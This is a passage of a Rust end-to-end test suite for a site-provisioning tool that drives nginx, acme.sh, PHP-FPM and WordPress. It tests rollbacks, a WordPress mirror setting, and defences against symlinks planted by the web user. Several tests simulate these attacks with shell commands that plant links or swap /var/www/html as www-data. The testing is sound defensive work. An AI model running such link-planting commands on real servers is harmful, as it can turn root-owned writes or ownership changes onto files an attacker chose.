            let child = std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
                .args(["spawn", site, "--no-wp"])
                .env("PATH", path)
                .env("NGINX_SITE", site)
                .env("NGINX_PLAN", format!("-sreload2:served-fail {rollback}"))
                .stdout(std::process::Stdio::piped())
                .stderr(std::process::Stdio::piped())
                .spawn()
                .unwrap();
            Self {
                site: SslTestSite(site),
                rollback,
                dir,
                child,
            }
        }

        /// Waits (up to 30 s) until the planned nginx call hangs. Returns
        /// whether it does.
        fn wait_until_hanging(&self) -> bool {
            poll_for(30, || !self.hung_pid().is_empty())
        }

        /// Pid of the hung stub, empty if none hung (yet).
        fn hung_pid(&self) -> String {
            let pid = std::fs::read_to_string(self.dir.path().join("hang.pid"));
            pid.unwrap_or_default().trim().to_string()
        }

        /// Waits for the end. Asserts exit 1, that the rollback announced its
        /// reload, finished and left nothing, and that a hung nginx is dead.
        ///
        /// # Returns
        ///
        /// e2sp's stderr.
        fn finish(self) -> String {
            let (plan, pid) = (self.rollback, self.dir.path().join("hang.pid"));
            let out = self.child.wait_with_output().unwrap();
            let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
            let stdout = String::from_utf8_lossy(&out.stdout);
            assert_eq!(out.status.code(), Some(1), "{plan}: {stdout}{stderr}");
            assert!(!stderr.contains("SITE NEVER SERVED"), "{plan}: {stderr}");
            assert!(
                stdout.contains("\nReverting: Reloading Nginx\nSite creation process reverted"),
                "{plan}: {stdout}"
            );
            assert_eq!(self.site.site_leftovers(), Vec::<String>::new(), "{plan}");
            if plan.contains(":hang") {
                let sleep = std::fs::read_to_string(pid).unwrap();
                assert!(poll_for(5, || pid_dead(sleep.trim())), "{plan}: {sleep}");
            }
            stderr
        }
    }

    /// `e2sp spawn <site> --ssl --no-wp` whose certificate request fails (fake
    /// acme.sh) only once nginx serves the site: `nginx -s reload` is
    /// asynchronous, so otherwise "no longer served" could be observed before
    /// the site was ever loaded. Asserts exit 1 and a complete rollback.
    ///
    /// # Arguments
    ///
    /// * `cleanup` - Guard of the site.
    /// * `before_failure` - Shell command to run just before the request fails.
    ///
    /// # Returns
    ///
    /// e2sp's stderr.
    fn failed_spawn_of_a_served_site(cleanup: &mut SslCleanup, before_failure: &str) -> String {
        let site = cleanup.site.0;
        // The site directory is still empty, so its server block answers 403.
        let script = format!(
            r#"case " $* " in *" --issue "*)
    for _ in $(seq 50); do
        code=$(curl -s -o /dev/null -w '%{{http_code}}' -H 'Host: {site}' http://127.0.0.1/)
        [ "$code" = 403 ] && break
        sleep 0.1
    done
    [ "$code" = 403 ] || echo "SITE NEVER SERVED ($code)" >&2
    {before_failure} ;;
esac
exec /usr/local/bin/acme.sh "$@""#
        );
        let (_dir, path) = urls_path_shim("acme.sh", &script);
        let out = cmd!()
            .args(["spawn", site, "--ssl", "--no-wp"])
            .env("PATH", path)
            .env(FAKE_ACME_FAIL_ENV, "issue")
            .output()
            .unwrap();
        cleanup.delete_site = out.status.success();
        let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(stderr.contains("Domain verification failed"), "{stderr}");
        assert!(!stderr.contains("SITE NEVER SERVED"), "{stderr}");
        assert_rolled_back(&cleanup.site);
        stderr
    }

    /// The one line of `stderr` saying nginx may still serve `site`.
    fn still_served_line<'a>(stderr: &'a str, site: &str) -> &'a str {
        let prefix = format!("{STILL_SERVED}{site}': ");
        let lines: Vec<&str> = stderr
            .lines()
            .filter(|line| line.starts_with(STILL_SERVED))
            .collect();
        assert_eq!(lines.len(), 1, "{stderr}");
        assert!(lines[0].starts_with(&prefix), "{stderr}");
        assert!(lines[0].ends_with(RELOAD_BY_HAND), "{stderr}");
        lines[0]
    }

    /// After a `spawn --ssl` that fails once nginx serves the site (injected
    /// verification error), nginx no longer knows the name, and the rollback
    /// shows neither a warning nor nginx's own notice about the reload.
    #[test]
    #[ignore]
    fn test_unload_failed_ssl_spawn_is_no_longer_served_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_unload_failed_ssl_spawn_is_no_longer_served_as_root") {
            return;
        }
        let mut cleanup = x67_guard("unload-ssl.e2sp.test");
        let stderr = failed_spawn_of_a_served_site(&mut cleanup, "true");
        assert!(!stderr.contains(STILL_SERVED), "{stderr}");
        let rollback = stderr.split_once("reverting changes").unwrap().1;
        assert!(!rollback.contains("signal process started"), "{stderr}");
        assert_answers_like_unknown_host(cleanup.site.0);
    }

    /// Someone else's config breaks during the spawn: the rollback removes
    /// everything but does not reload, and says so (the site's server block
    /// does still answer). Once the config is fixed, a reload drops the site.
    #[test]
    #[ignore]
    fn test_unload_reports_an_unrelated_broken_config_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_unload_reports_an_unrelated_broken_config_as_root") {
            return;
        }
        let mut cleanup = x67_guard("unload-broken.e2sp.test");
        let site = cleanup.site.0;
        let broken = "/etc/nginx/conf.d/unload-foreign.e2sp.test.conf";
        assert!(std::fs::symlink_metadata(broken).is_err(), "{broken}");
        let _broken_guard = RemoveOnDrop(broken.to_string());
        let stderr =
            failed_spawn_of_a_served_site(&mut cleanup, &format!("echo 'broken' > {broken}"));
        let line = still_served_line(&stderr, site);
        assert!(line.contains("configuration is invalid"), "{stderr}");
        let (status, response) = http_get(site, "/");
        assert_eq!(status, 404, "{response}");

        std::fs::remove_file(broken).unwrap();
        reload_nginx_checked();
        assert_answers_like_unknown_host(site);
    }

    /// The spawn's final reload fails; then, in its rollback, nginx works,
    /// fails or hangs (real 60 s limit). The rollback always finishes, and
    /// tells unless nginx was reloaded.
    ///
    /// No spawn removes its config while another one runs the real nginx:
    /// nginx lists `conf.d/*.conf` before opening the files, so it would fail
    /// on the missing one. Only the two hanging spawns overlap, and the second
    /// starts once the first has nothing left to remove.
    #[test]
    #[ignore]
    fn test_unload_survives_a_failing_or_hanging_nginx_as_root() {
        let _root = root_test_lock();
        assert!(std::path::Path::new(REAL_NGINX).exists());
        const OK: &str = "unload-ok.e2sp.test";
        const FAIL: &str = "unload-fail.e2sp.test";
        const HANG_CHECK: &str = "unload-hang-t.e2sp.test";
        const HANG_RELOAD: &str = "unload-hang-reload.e2sp.test";
        let _guards = [OK, FAIL, HANG_CHECK, HANG_RELOAD].map(LifecycleCleanup::fresh);

        let stderr = PlannedSpawn::start(OK, "").finish();
        assert!(!stderr.contains(STILL_SERVED), "{stderr}");
        // Before any other reload: only its own rollback can have unloaded it.
        assert_answers_like_unknown_host(OK);

        // `-t` runs: before, after the config, rollback. Reloads: first, final, rollback.
        let stderr = PlannedSpawn::start(FAIL, "-sreload3:fail").finish();
        let line = still_served_line(&stderr, FAIL);
        assert!(line.contains("Nginx reload failed with status: exit status: 1"));

        let check = PlannedSpawn::start(HANG_CHECK, "-t3:hang");
        let hanging = check.wait_until_hanging();
        let_the_next_run_overlap(&check.child);
        let reload = PlannedSpawn::start(HANG_RELOAD, "-sreload3:hang");
        let (check, reload) = (check.finish(), reload.finish());
        assert!(hanging, "nginx -t did not hang within 30 s");
        let line = still_served_line(&check, HANG_CHECK);
        assert!(line.contains("nginx -t timed out after 60 s and was killed"));
        let line = still_served_line(&reload, HANG_RELOAD);
        assert!(line.contains("nginx -s reload timed out after 60 s and was killed"));

        reload_nginx_checked();
        for site in [FAIL, HANG_CHECK, HANG_RELOAD] {
            assert_answers_like_unknown_host(site);
        }
    }

    /// The first reload reaches nginx but is killed at the (real) time limit:
    /// the site may be live, so the rollback reloads nginx, which drops it.
    #[test]
    #[ignore]
    fn test_unload_after_a_first_reload_killed_at_its_limit_as_root() {
        let _root = root_test_lock();
        assert!(std::path::Path::new(REAL_NGINX).exists());
        const SITE: &str = "unload-late.e2sp.test";
        let _guard = LifecycleCleanup::fresh(SITE);
        let stderr = PlannedSpawn::start_with(RELOADS_THEN_HANGS, SITE, "first:hang").finish();
        let cause = "Failed to reload Nginx: nginx -s reload timed out after 60 s and was killed";
        assert!(stderr.contains(cause), "{stderr}");
        assert!(!stderr.contains(STILL_SERVED), "{stderr}");
        assert_answers_like_unknown_host(SITE);
    }

    // ===== END rollback reload =====

    // ===== BEGIN restored PHP switch: `update --php --ssl` that ends in a restore =====

    /// `update --php --ssl` while another config breaks right after acme.sh
    /// installed the certificate and reloaded nginx: the final `nginx -t`
    /// fails and the config file is restored, but nginx runs the new PHP
    /// version. The output must say so, and its command must bring the
    /// pre-update version back.
    #[test]
    #[ignore]
    fn test_restored_php_switch_may_still_be_live_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_restored_php_switch_may_still_be_live_as_root") {
            return;
        }
        let mut cleanup = x67_guard("restored-php.e2sp.test");
        let site = cleanup.site.0;
        x67_ok(&mut cleanup, &["spawn", site, "--no-wp", "--php", "8.3"]);
        let page = format!("{}/version.php", cleanup.site.root());
        std::fs::write(page, "<?php echo 'php=', PHP_VERSION;").unwrap();
        let assert_runs = |version: &str| {
            let failure = format!("{site} never ran PHP {version}");
            retry_until(&failure, || match http_get(site, "/version.php") {
                (200, body) if body.contains(&format!("php={version}.")) => Ok(()),
                (_, body) => Err(body),
            });
        };
        assert_runs("8.3");
        let before = file_bytes(&cleanup.site.conf());

        let broken = "/etc/nginx/conf.d/restored-foreign.e2sp.test.conf";
        assert!(std::fs::symlink_metadata(broken).is_err(), "{broken}");
        let broken_guard = RemoveOnDrop(broken.to_string());
        // Breaks nginx's config only once acme.sh's (asynchronous) reload is live.
        let script = format!(
            r#"/usr/local/bin/acme.sh "$@"
code=$?
case " $* " in *" --install-cert "*)
    for _ in $(seq 50); do
        curl -s -H 'Host: {site}' http://127.0.0.1/version.php | grep -q 'php=8.5' && break
        sleep 0.1
    done
    echo broken > {broken} ;;
esac
exit $code"#
        );
        let (_dir, path) = urls_path_shim("acme.sh", &script);
        let out = cmd!()
            .args(["update", site, "--php", "8.5", "--ssl"])
            .env("PATH", path)
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert_eq!(file_bytes(&cleanup.site.conf()), before);
        assert_runs("8.5");
        assert!(
            stderr.contains("acme.sh may already have reloaded Nginx with the new PHP version"),
            "{stderr}"
        );
        assert!(
            stderr.contains("run: sudo nginx -t && sudo systemctl reload nginx"),
            "{stderr}"
        );
        assert!(!stderr.contains("Nginx was not reloaded"), "{stderr}");
        // The failed SSL step removed its certificates, so none are claimed kept.
        assert!(!std::path::Path::new(&cleanup.site.ssl_root()).exists());
        assert!(
            stderr.contains("Files the successful steps created"),
            "{stderr}"
        );

        drop(broken_guard);
        reload_nginx_checked();
        assert_runs("8.3");
    }

    // ===== END restored PHP switch =====

    // ===== BEGIN repeated update: nginx must follow, also after `kill -9` =====

    /// nginx that kills its caller, e2sp, instead of the reload once the config
    /// `conf` contains `change`; like a run that ended right before its reload.
    /// No reload of an earlier command loads the change either.
    fn killed_before_reload(conf: &str, change: &str, args: &[&str]) {
        use std::os::unix::process::ExitStatusExt;
        wait_for_pending_reloads();
        let script = format!(
            "if [ \"$1\" = -s ] && grep -q '{change}' '{conf}'; then\n\
             kill -9 \"$PPID\"; exit 1\nfi\n\
             exec /usr/sbin/nginx \"$@\""
        );
        let (_dir, path) = urls_path_shim("nginx", &script);
        let out = cmd!().args(args).env("PATH", path).output().unwrap();
        assert_eq!(out.status.signal(), Some(libc::SIGKILL), "{out:?}");
        let config = std::fs::read_to_string(conf).unwrap();
        assert!(config.contains(change), "{config}");
    }

    /// `update --php` killed before its reload: the config names the new version
    /// and nginx runs the old one. The repeat has nothing to change, but says so
    /// only once nginx has loaded the config: also if `--wp` fails in both runs,
    /// because the site has a WordPress.
    #[test]
    #[ignore]
    fn test_repeat_of_a_killed_php_switch_reaches_nginx_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_repeat_of_a_killed_php_switch_reaches_nginx_as_root";
        if !e2e_image_or_skip(TEST, "it needs PHP 8.3 and 8.5") {
            return;
        }
        let mut cleanup = x67_guard("killed-php.e2sp.test");
        let site = cleanup.site.0;
        x67_ok(&mut cleanup, &["spawn", site, "--no-wp", "--php", "8.3"]);
        let page = format!("{}/version.php", cleanup.site.root());
        std::fs::write(page, "<?php echo 'php=', PHP_VERSION;").unwrap();
        let assert_runs = |version: &str| {
            let failure = format!("{site} never ran PHP {version}");
            retry_until(&failure, || match http_get(site, "/version.php") {
                (200, body) if body.contains(&format!("php={version}.")) => Ok(()),
                (_, body) => Err(body),
            });
        };
        assert_runs("8.3");
        let update = ["update", site, "--php", "8.5"];
        killed_before_reload(&cleanup.site.conf(), "php8.5-fpm", &update);
        assert_runs("8.3");

        let stdout = x67_ok(&mut cleanup, &update);
        assert!(stdout.contains("nothing to change"), "{stdout}");
        assert!(!stdout.contains("reloaded"), "{stdout}");
        assert_runs("8.5");

        let wp_config = format!("{}/wp-config.php", cleanup.site.root());
        std::fs::write(wp_config, "<?php\n").unwrap();
        let update = ["update", site, "--php", "8.3", "--wp"];
        killed_before_reload(&cleanup.site.conf(), "php8.3-fpm", &update);
        assert_runs("8.5");
        let (code, stdout, stderr) = x67_run(&mut cleanup, &update);
        assert_eq!(code, Some(1), "{stderr}");
        assert!(stdout.contains("nothing to change"), "{stdout}");
        assert!(
            stderr.contains("WordPress seems to already exist"),
            "{stderr}"
        );
        assert!(!stderr.contains("reload"), "{stderr}");
        assert_runs("8.3");
    }

    /// `update --ssl` killed before its last reload: nginx has never seen the
    /// HTTPS block. The repeat of the static site is not refused as "not live".
    /// (With URLs still to be switched, the reload comes at the end:
    /// `UrlSwitch::Resume`.)
    #[test]
    #[ignore]
    fn test_repeat_of_a_killed_ssl_update_serves_https_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_repeat_of_a_killed_ssl_update_serves_https_as_root";
        if !x67_may_run(TEST, false) {
            return;
        }
        let mut cleanup = x67_guard("killed-ssl.e2sp.test");
        let site = cleanup.site.0;
        x67_ok(&mut cleanup, &["spawn", site, "--no-wp"]);
        let update = ["update", site, "--ssl"];
        killed_before_reload(&cleanup.site.conf(), "listen 443", &update);

        let stdout = x67_ok(&mut cleanup, &update);
        assert!(stdout.contains("nothing to change"), "{stdout}");
        https_get(&cleanup.site, 200);
    }

    // ===== END repeated update =====

    // ===== BEGIN WordPress download mirror (follow-up): [wordpress] download_url =====
    // Container only (they write /etc/e2sp/config.toml, see
    // `support::e2e_image_or_skip`). Domains `mirror-*.e2sp.test`. Reuses the
    // P6.4 helpers (`LifecycleCleanup`, `ConfigFileGuard`, `e2sp_refused`).

    /// A pinned wordpress.org release, so the installed version proves the
    /// configured URL (not the default `latest.tar.gz`) was downloaded.
    const MIRROR_PINNED_VERSION: &str = "6.8.3";

    /// Token-like marker in a refused URL: must never be printed.
    const MIRROR_URL_TOKEN: &str = "Tk-mirror-SECRET-31";

    /// Asserts `site`'s WordPress files are release [`MIRROR_PINNED_VERSION`].
    fn assert_wp_version(site: &SslTestSite) {
        let version =
            std::fs::read_to_string(format!("{}/wp-includes/version.php", site.root())).unwrap();
        let expected = format!("$wp_version = '{MIRROR_PINNED_VERSION}';");
        assert!(version.contains(&expected), "{} is not {expected}", site.0);
    }

    /// `[wordpress] download_url` is what `spawn` and `update --wp` download
    /// (a pinned release instead of `latest`), and the output names only its
    /// host. Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_mirror_download_url_is_used_by_spawn_and_update_as_root() {
        let _root = root_test_lock();
        if !e2e_image_or_skip(
            "test_mirror_download_url_is_used_by_spawn_and_update_as_root",
            &format!("writes {E2SP_CONFIG_FILE}"),
        ) {
            return;
        }
        let mut spawned = LifecycleCleanup::fresh("mirror-spawn.e2sp.test");
        let mut updated = LifecycleCleanup::fresh("mirror-update.e2sp.test");
        let _config = ConfigFileGuard::install(&format!(
            "[wordpress]\ndownload_url = \"https://wordpress.org/wordpress-{MIRROR_PINNED_VERSION}.tar.gz\"\n"
        ));

        let stdout = spawned.spawn(&[]);
        assert!(
            stdout.contains("(downloaded from wordpress.org)"),
            "{stdout}"
        );
        assert_wp_version(&spawned.site);
        assert_serves_wp_installer(spawned.site.0);

        updated.spawn(&["--no-wp"]);
        let stdout = e2sp_ok(&["update", updated.site.0, "--wp"]);
        assert!(stdout.contains("Download from: wordpress.org"), "{stdout}");
        assert_wp_version(&updated.site);
    }

    /// A refused `download_url` (plain http) stops `spawn` and `update --wp`
    /// before any change, naming the rule but never the URL; a static spawn
    /// (`--no-wp`) does not read the file and still works.
    #[test]
    #[ignore]
    fn test_mirror_refused_url_changes_nothing_as_root() {
        let _root = root_test_lock();
        if !e2e_image_or_skip(
            "test_mirror_refused_url_changes_nothing_as_root",
            &format!("writes {E2SP_CONFIG_FILE}"),
        ) {
            return;
        }
        let refused = SslTestSite("mirror-refused.e2sp.test");
        refused.assert_fresh();
        let mut static_site = LifecycleCleanup::fresh("mirror-static.e2sp.test");
        let _config = ConfigFileGuard::install(&format!(
            "[wordpress]\ndownload_url = \"http://mirror.example/{MIRROR_URL_TOKEN}/wp.tar.gz\"\n"
        ));
        let rule = "wordpress.download_url must start with https://";

        let stderr = e2sp_refused(&["spawn", refused.0]);
        assert!(!stderr.contains(MIRROR_URL_TOKEN), "the URL was printed");
        assert!(stderr.contains(rule), "{stderr}");
        assert!(stderr.contains("Nothing was changed"), "{stderr}");
        assert_eq!(refused.site_leftovers(), Vec::<String>::new());

        static_site.spawn(&["--no-wp"]);
        let stderr = e2sp_refused(&["update", static_site.site.0, "--wp"]);
        assert!(!stderr.contains(MIRROR_URL_TOKEN), "the URL was printed");
        assert!(stderr.contains(rule), "{stderr}");
        let root = static_site.site.root();
        assert!(!std::path::Path::new(&format!("{root}/wp-config.php")).exists());
        assert!(!std::path::Path::new(&format!("{root}/wp-includes")).exists());
        assert!(!database_exists(&static_site.site.db_name()));
        assert_serves_static_index(static_site.site.0);
    }

    // ===== END WordPress download mirror =====

    // ===== BEGIN site tree hardening: links planted in a 0777 site root =====
    // Domains `tree-*.e2sp.test`. Reuses the P6.4 helpers. The target of every
    // link is a throwaway directory of the test, never a system path.

    /// A root-owned directory (0755) with one private file (0600), outside any
    /// site: what a planted link points to. Removed on drop.
    struct Outside(tempfile::TempDir);

    impl Outside {
        /// Creates it under the system temp directory.
        fn new() -> Self {
            use std::os::unix::fs::PermissionsExt;
            let outside = Self(tempfile::TempDir::new().unwrap());
            std::fs::write(outside.file(), "private").unwrap();
            for (path, mode) in [(outside.dir(), 0o755), (outside.file(), 0o600)] {
                std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
            }
            outside.assert_untouched();
            outside
        }

        /// The directory.
        fn dir(&self) -> String {
            self.0.path().to_str().unwrap().to_string()
        }

        /// The file in it.
        fn file(&self) -> String {
            format!("{}/private", self.dir())
        }

        /// Asserts owner, mode and content are still those of [`Self::new`].
        fn assert_untouched(&self) {
            use std::os::unix::fs::MetadataExt;
            for (path, mode) in [(self.dir(), 0o755), (self.file(), 0o600)] {
                let meta = std::fs::metadata(&path).unwrap();
                assert_eq!(
                    (meta.uid(), meta.gid(), meta.mode() & 0o7777),
                    (0, 0, mode),
                    "{path}: owner/mode changed (mode {:o})",
                    meta.mode()
                );
            }
            assert_eq!(std::fs::read_to_string(self.file()).unwrap(), "private");
            assert_eq!(std::fs::read_dir(self.dir()).unwrap().count(), 1);
        }
    }

    /// As `www-data` (what a site's PHP can do), makes `link` a symlink to
    /// `target`, creating the link's parent directories.
    fn plant_link_as_web_user(link: &str, target: &str) {
        let script = r#"mkdir -p "$(dirname "$1")" && ln -s "$2" "$1""#;
        let out = std::process::Command::new("runuser")
            .args(["-u", "www-data", "--", "sh", "-c", script, "sh"])
            .args([link, target])
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
    }

    /// `update --wp` on a static site where `www-data` made `wp-content` or
    /// `wp-content/uploads` a symlink to a root-owned directory: refused
    /// before anything is installed, the directory keeps owner and mode, and
    /// the update works once the link is gone.
    #[test]
    #[ignore]
    fn test_tree_update_wp_refuses_planted_links_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("tree-update.e2sp.test");
        life.spawn(&["--no-wp"]);
        let root = life.site.root();
        for relative in ["wp-content/uploads", "wp-content"] {
            let outside = Outside::new();
            let link = format!("{root}/{relative}");
            plant_link_as_web_user(&link, &outside.dir());

            let out = e2sp(&["update", life.site.0, "--wp"]);
            outside.assert_untouched();
            let stderr = String::from_utf8_lossy(&out.stderr);
            assert_eq!(out.status.code(), Some(1), "{stderr}");
            assert!(
                stderr.contains(&format!("'{link}' is a symbolic link")),
                "{stderr}"
            );
            assert!(!std::path::Path::new(&format!("{root}/wp-includes")).exists());
            assert!(!database_exists(&life.site.db_name()));
            remove_test_path(&format!("{root}/wp-content"));
        }
        e2sp_ok(&["update", life.site.0, "--wp"]);
        assert_serves_wp_installer(life.site.0);
        life.delete();
    }

    /// The same link planted while `spawn` is still downloading WordPress, so
    /// only the final step can notice it: the spawn fails and is rolled back,
    /// the directory behind the link untouched.
    #[test]
    #[ignore]
    fn test_tree_spawn_ignores_link_planted_meanwhile_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("tree-spawn.e2sp.test");
        let outside = Outside::new();
        let root = life.site.root();
        let (link, target) = (format!("{root}/wp-content/uploads"), outside.dir());
        let planter = std::thread::spawn(move || {
            // The PHP-writable root exists seconds before the archive arrives.
            let writable = || {
                use std::os::unix::fs::MetadataExt;
                std::fs::metadata(&root).is_ok_and(|m| m.uid() != 0 && m.mode() & 0o002 != 0)
            };
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
            while !writable() && std::time::Instant::now() < deadline {
                std::thread::sleep(std::time::Duration::from_millis(1));
            }
            plant_link_as_web_user(&link, &target);
        });
        let out = e2sp(&["spawn", life.site.0]);
        life.delete_site = out.status.success();
        planter.join().unwrap();
        outside.assert_untouched();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains("wp-content/uploads' is a symbolic link"),
            "{stderr}"
        );
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// The ownership hand-over leaves symlinks and hard links in the site
    /// alone: the file behind them keeps its owner; everything else is
    /// handed over.
    #[test]
    #[ignore]
    fn test_tree_update_wp_never_hands_over_linked_files_as_root() {
        let _root = root_test_lock();
        use std::os::unix::fs::MetadataExt;
        let mut life = LifecycleCleanup::fresh("tree-chown.e2sp.test");
        life.spawn(&["--no-wp"]);
        // Separate targets: a hard link already protects its file from being
        // handed over, which would hide a followed symlink to it.
        let (hard, outside) = (Outside::new(), Outside::new());
        let root = life.site.root();
        std::fs::hard_link(hard.file(), format!("{root}/hard")).unwrap();
        plant_link_as_web_user(&format!("{root}/soft"), &outside.file());
        plant_link_as_web_user(&format!("{root}/soft-dir"), &outside.dir());
        std::fs::write(format!("{root}/plain"), "by root").unwrap();

        e2sp_ok(&["update", life.site.0, "--wp"]);
        hard.assert_untouched();
        outside.assert_untouched();
        for handed_over in ["plain", "wp-config.php", "wp-content/uploads"] {
            let meta = std::fs::metadata(format!("{root}/{handed_over}")).unwrap();
            assert_ne!(meta.uid(), 0, "{handed_over} still belongs to root");
        }
        life.delete();
        hard.assert_untouched();
        outside.assert_untouched();
    }

    /// Where others can write to `/var/www/html`, even the admin's site-root
    /// link is refused; the message names that directory, but no command to close
    /// it: it may be open on purpose. Where only root can write, it works.
    #[test]
    #[ignore]
    fn test_tree_site_root_link_refusal_names_the_parent_as_root() {
        let _root = root_test_lock();
        use std::os::unix::fs::PermissionsExt;
        let test = "test_tree_site_root_link_refusal_names_the_parent_as_root";
        if !e2e_image_or_skip(test, "changes the mode of /var/www/html") {
            return;
        }
        /// Restores the mode of the sites directory on drop.
        struct SitesMode;
        impl SitesMode {
            /// Sets the mode.
            fn set(mode: u32) {
                let mode = std::fs::Permissions::from_mode(mode);
                std::fs::set_permissions("/var/www/html", mode).unwrap();
            }
        }
        impl Drop for SitesMode {
            fn drop(&mut self) {
                Self::set(0o755);
            }
        }
        let mut life = LifecycleCleanup::fresh("tree-parent.e2sp.test");
        life.spawn(&["--no-wp"]);
        let elsewhere = tempfile::TempDir::new().unwrap();
        std::fs::set_permissions(elsewhere.path(), std::fs::Permissions::from_mode(0o755)).unwrap();
        let real = elsewhere.path().join("site");
        std::fs::rename(life.site.root(), &real).unwrap();
        std::os::unix::fs::symlink(&real, life.site.root()).unwrap();

        let restore = SitesMode;
        SitesMode::set(0o777);
        let stderr = e2sp_refused(&["update", life.site.0, "--wp"]);
        for part in [
            "'/var/www/html' must not be group/world-writable (mode 0777)",
            "Put a real directory in its place",
        ] {
            assert!(stderr.contains(part), "{stderr}");
        }
        assert!(!stderr.contains("chmod"), "{stderr}");
        assert!(!real.join("wp-includes").exists());
        drop(restore);
        e2sp_ok(&["update", life.site.0, "--wp"]);
        life.delete();
    }

    /// An admin's own link at the site root (`/var/www/html` is root-owned, so
    /// nobody else can make one) keeps working: `update --wp` installs and
    /// hands over behind it; `delete` removes only the link.
    #[test]
    #[ignore]
    fn test_tree_admin_site_root_link_still_works_as_root() {
        let _root = root_test_lock();
        use std::os::unix::fs::{MetadataExt, PermissionsExt};
        let mut life = LifecycleCleanup::fresh("tree-admin.e2sp.test");
        life.spawn(&["--no-wp"]);
        let elsewhere = tempfile::TempDir::new().unwrap();
        std::fs::set_permissions(elsewhere.path(), std::fs::Permissions::from_mode(0o755)).unwrap();
        let real = elsewhere.path().join("site");
        std::fs::rename(life.site.root(), &real).unwrap();
        std::os::unix::fs::symlink(&real, life.site.root()).unwrap();

        e2sp_ok(&["update", life.site.0, "--wp"]);
        assert_serves_wp_installer(life.site.0);
        for handed_over in ["wp-config.php", "wp-content/uploads"] {
            assert_ne!(std::fs::metadata(real.join(handed_over)).unwrap().uid(), 0);
        }
        life.delete();
        assert!(std::fs::symlink_metadata(life.site.root()).is_err());
        assert!(real.join("wp-config.php").exists());
    }

    // ===== END site tree hardening =====

    // ===== BEGIN open sites directory: /var/www and /var/www/html as on e2eQA =====
    // Domains `open-*.e2sp.test`. There anybody can replace `/var/www/html`, or
    // rename what root keeps in it, on purpose; the attacks run as `www-data`.

    /// The directory holding the site roots, and the one it is in.
    const SITES_DIR: &str = "/var/www/html";
    const WWW_DIR: &str = "/var/www";

    /// Where [`OpenSites`] keeps the real sites directory while there is a link in its place.
    const SITES_DIR_MOVED: &str = "/var/www/html.moved";

    /// Shell commands that put a link to `$TARGET` in the place of [`SITES_DIR`].
    const SWAP_SITES_DIR: &str = "runuser -u www-data -- mv /var/www/html /var/www/html.moved && \
         runuser -u www-data -- ln -s \"$TARGET\" /var/www/html";

    /// Gives both directories the owners and modes of e2eQA; on drop puts back
    /// the sites directory, if it was moved, and owners and modes.
    struct OpenSites([(&'static str, u32, u32, u32); 2]);

    impl OpenSites {
        /// Opens them. `None` outside the e2e image (`test` is skipped).
        fn new(test: &str) -> Option<Self> {
            use std::os::unix::fs::MetadataExt;
            if !e2e_image_or_skip(test, "opens /var/www to all and moves /var/www/html") {
                return None;
            }
            let before = [WWW_DIR, SITES_DIR].map(|dir| {
                let meta = std::fs::symlink_metadata(dir).unwrap();
                assert!(meta.is_dir(), "{dir}");
                (dir, meta.uid(), meta.gid(), meta.mode() & 0o7777)
            });
            let guard = Self(before);
            Self::make_movable();
            let web = nix::unistd::User::from_name("www-data").unwrap().unwrap();
            Self::set(WWW_DIR, 0, 0, 0o777);
            Self::set(SITES_DIR, web.uid.as_raw(), web.gid.as_raw(), 0o777);
            Some(guard)
        }

        /// Docker's file system cannot rename a directory that comes with the
        /// image, so this puts a new one with the same content in its place.
        fn make_movable() {
            let new = format!("{SITES_DIR}.new");
            std::fs::create_dir(&new).unwrap();
            for entry in std::fs::read_dir(SITES_DIR).unwrap() {
                let entry = entry.unwrap();
                let to = std::path::Path::new(&new).join(entry.file_name());
                std::fs::rename(entry.path(), to).unwrap();
            }
            std::fs::remove_dir(SITES_DIR).unwrap();
            std::fs::rename(&new, SITES_DIR).unwrap();
        }

        /// Sets owner and mode of `dir`.
        fn set(dir: &str, uid: u32, gid: u32, mode: u32) {
            use std::os::unix::fs::PermissionsExt;
            std::os::unix::fs::chown(dir, Some(uid), Some(gid)).unwrap();
            std::fs::set_permissions(dir, std::fs::Permissions::from_mode(mode)).unwrap();
        }

        /// Replaces the sites directory by a link to `target`, as `www-data`.
        fn swap(&self, target: &std::path::Path) {
            let out = std::process::Command::new("sh")
                .args(["-c", SWAP_SITES_DIR])
                .env("TARGET", target)
                .output()
                .unwrap();
            assert!(out.status.success(), "{out:?}");
        }

        /// Puts the real sites directory back, if there is a link in its place.
        fn put_back(&self) {
            if std::path::Path::new(SITES_DIR_MOVED).exists() {
                std::fs::remove_file(SITES_DIR).unwrap();
                std::fs::rename(SITES_DIR_MOVED, SITES_DIR).unwrap();
                replace_php_workers();
            }
        }
    }

    /// Has the PHP-FPM masters replace their workers, and waits until the old ones are
    /// gone. A worker that ran a script while [`SITES_DIR`] was a symlink remembers
    /// where that led for two minutes (`realpath_cache_ttl`), and answers 404 for the
    /// sites of later tests.
    fn replace_php_workers() {
        let script = r#"old=$(pgrep -f '^php-fpm: pool') || exit 0
            kill -QUIT $old
            for _ in $(seq 100); do
                alive=
                for pid in $old; do kill -0 $pid 2>/dev/null && alive=yes; done
                [ -n "$alive" ] || exit 0
                sleep 0.1
            done
            exit 1"#;
        let out = std::process::Command::new("sh")
            .args(["-c", script])
            .output();
        let done = out.is_ok_and(|out| out.status.success());
        // Not a panic: this also runs on drop.
        if !done {
            eprintln!("PHP-FPM workers may remember another {SITES_DIR}");
        }
    }

    impl Drop for OpenSites {
